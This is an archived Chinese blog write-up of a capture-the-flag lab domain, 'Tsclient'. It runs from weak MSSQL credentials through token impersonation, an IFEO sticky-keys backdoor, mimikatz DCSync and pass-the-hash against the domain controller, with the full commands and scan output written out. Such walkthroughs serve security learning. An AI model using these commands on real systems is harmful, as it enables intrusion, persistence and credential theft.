---
title: 靶场日记-Tsclient
author: 1nv-qaq
blog_name: 『1nv_qaq's Blog』
blog_url: https://yinwww.wang/
source_url: https://yinwww.wang/2025/05/16/%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0-Tsclient
published_at: '2025-05-16'
archived_at: '2027-01-01'
category: 02-redteam-intranet
tags:
- 渗透测试
summary: 39.99.137.104 fscan扫一下 mssql存在sa:1qaz!QAZ弱密码，MDUT连接，激活XPCmdshell C:/迅雷下载/SweetPotato.exe -a whoami提权成功 添加用户qaq1nv:AbcD9635!成功远程登录，找到flag01
  flag{30084de3-424b-4a...
license: 版权归原作者所有
content_hash: sha256:87b98df67e6d70c8353b083062c5ec8e68fcddf7de038ecd586ed8990a2f7f5f
---

> **原文标题**：靶场日记-Tsclient
> **作者 / 博客**：1nv-qaq（[『1nv_qaq's Blog』](https://yinwww.wang/)）
> **原文链接**：<https://yinwww.wang/2025/05/16/%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0-Tsclient>
> **发布日期**：2025-05-16 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

`39.99.137.104`

fscan扫一下

![img](./images/01.webp)

mssql存在`sa:1qaz!QAZ`弱密码，MDUT连接，激活`XP_Cmdshell`

![img](./images/02.webp)

`C:/迅雷下载/SweetPotato.exe -a whoami`提权成功

![img](./images/03.webp)

```
C:/迅雷下载/SweetPotato.exe -a "net user qaq1nv AbcD9635! /add"
C:/迅雷下载/SweetPotato.exe -a "net localgroup administrators qaq1nv /add"
```

添加用户`qaq1nv:AbcD9635!`成功远程登录，找到flag01

![img](./images/04.webp)

`flag{30084de3-424b-4a37-b4e4-9bcf77e696dd}`

`ipconfig`看一下网络情况`172.22.8.18`

![img](./images/05.webp)

传`fscan.exe`扫内网

```
C:\Users\qaq1nv\Desktop>fscan.exe -h 172.22.8.18/24

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.4
start infoscan
trying RunIcmp2
The current user permissions unable to send icmp packets
start ping
(icmp) Target 172.22.8.31     is alive
(icmp) Target 172.22.8.18     is alive
(icmp) Target 172.22.8.46     is alive
(icmp) Target 172.22.8.15     is alive
[*] Icmp alive hosts len is: 4
172.22.8.31:139 open
172.22.8.15:135 open
172.22.8.31:135 open
172.22.8.46:135 open
172.22.8.18:139 open
172.22.8.18:135 open
172.22.8.46:80 open
172.22.8.18:1433 open
172.22.8.15:445 open
172.22.8.46:445 open
172.22.8.31:445 open
172.22.8.18:445 open
172.22.8.15:139 open
172.22.8.46:139 open
172.22.8.18:80 open
172.22.8.15:88 open
[*] alive ports len is: 16
start vulscan
[*] NetInfo
[*]172.22.8.18
   [->]WIN-WEB
   [->]172.22.8.18
   [->]2001:0:348b:fb58:2863:628:d89c:7697
[*] WebTitle http://172.22.8.18        code:200 len:703    title:IIS Windows Server
[*] NetBios 172.22.8.31     XIAORANG\WIN19-CLIENT
[*] NetBios 172.22.8.15     [+] DC:XIAORANG\DC01
[*] NetInfo
[*]172.22.8.31
   [->]WIN19-CLIENT
   [->]172.22.8.31
[*] NetInfo
[*]172.22.8.46
   [->]WIN2016
   [->]172.22.8.46
[*] NetInfo
[*]172.22.8.15
   [->]DC01
   [->]172.22.8.15
[*] NetBios 172.22.8.46     WIN2016.xiaorang.lab                Windows Server 2016 Datacenter 14393
[*] WebTitle http://172.22.8.46        code:200 len:703    title:IIS Windows Server
[+] mssql 172.22.8.18:1433:sa 1qaz!QAZ
已完成 16/16
[*] 扫描结束,耗时: 9.8108366s
```

分析一下

```
172.22.8.15    DC域控
172.22.8.18    拿下
172.22.8.46    域内机器
172.22.8.31    域内机器
```

flag01提示去看`user sessions`，net user看一下

![img](./images/06.png)

还有一个John用户，`netstat -no`发现`3389`端口和`.31`的机器有连接

![img](./images/07.png)

`SharpToken`使用模拟令牌看一下John用户`SharpToken.exe execute "WIN-WEB\John" cmd true`

![img](./images/08.webp)

上次用Rubeus也报这个错，解决方案：服务器管理器->仪表盘->添加角色和功能->功能->勾选.net3.5->安装

![img](./images/09.webp)

管理员权限成功执行`C:\Windows\system32>"C:\Users\qaq1nv\Desktop\SharpToken.exe" execute "WIN-WEB\John" cmd true`，随后`net use`发现一个共享

![img](./images/10.webp)

算是点题了

```
dir \\TSCLIENT\C
type \\TSCLIENT\C\credential.txt
```

![img](./images/11.png)

得到一组账号密码`xiaorang.lab\Aldrich:Ald@rLMWuy7Z!#`并提示要镜像劫持，传frpc搭代理

![img](./images/12.png)

`proxychains4 rdesktop 172.22.8.31:3389`远程连接桌面，注意如果密码已过期windows下直接连不上，在kali修改密码成功登录，登进去的是`.46`的机器

![img](./images/13.webp)

查看权限，普通用户，无管理员权限

```
net group "domain admins" /domain

net config workstation
```

![img](./images/14.png)

结合之前的提示进行镜像劫持，查看注册表权限`get-acl -path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options" | fl *`

![img](./images/15.png)

发现普通用户可以对注册表进行创建和写入，于是我们设置shift后门

`REG ADD "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /t REG_SZ /d "C:\windows\system32\cmd.exe"`

也可以用放大镜提权

`REG ADD "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\magnify.exe" /v Debugger /t REG_SZ /d "C:\windows\system32\cmd.exe"`

成功提权，读flag02`type "C:\Users\Administrator\flag\flag02.txt"`

![img](./images/16.webp)

下面想办法给`.46`这台机器传mimikatz，可以利用上面发现的tsclient共享文件夹，在`.18`的机器上远程桌面连接`.46`的机器，设置好共享磁盘

![img](./images/17.webp)

登录`.46`可以看到`.18`的C盘内容，从而上传mimikatz

![img](./images/18.webp)

上线mimikatz，`win+L`锁屏失败换了个命令`rundll32.exe user32.dll,LockWorkStation`

```
log
privilege::debug
lsadump::dcsync /domain /all /csv
```

![img](./images/19.png)

最后hash传递打域控机器

`proxychains4 crackmapexec smb 172.22.8.15 -u administrator -H2c9d81bdcf3ec8b1def10328a7cc2f08 -d xiaorang.lab -x "type c:\users\administrator\flag\flag03.txt"`

![img](./images/20.webp)

`flag{22bfe1b4-522a-4927-8eed-72d50a88eb07}`
